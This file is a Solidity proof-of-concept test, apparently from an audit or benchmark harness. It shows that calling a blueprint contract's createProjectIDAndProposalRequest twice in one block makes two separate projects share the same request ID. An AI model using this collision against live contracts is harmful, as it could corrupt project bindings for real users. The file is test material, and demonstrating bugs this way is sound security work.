// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");
        string memory base64RecParam = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL = "https://app.crestal.network";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, base64RecParam, serverURL);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, base64RecParam, serverURL);
        vm.stopPrank();

        // Same block.timestamp + same user + same param => identical requestID
        assertEq(req1, req2, "request IDs should collide in same block");
        assertEq(blueprint.totalProposalRequest(), 2, "two proposal requests counted");

        (, bytes32 prop1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 prop2,) = blueprint.getProjectInfo(pid2);

        // Both distinct projects are bound to the same colliding requestID
        assertEq(prop1, prop2, "projects share the same proposal request ID");
        assertEq(prop1, req1, "project proposal ID mismatch");
    }
}
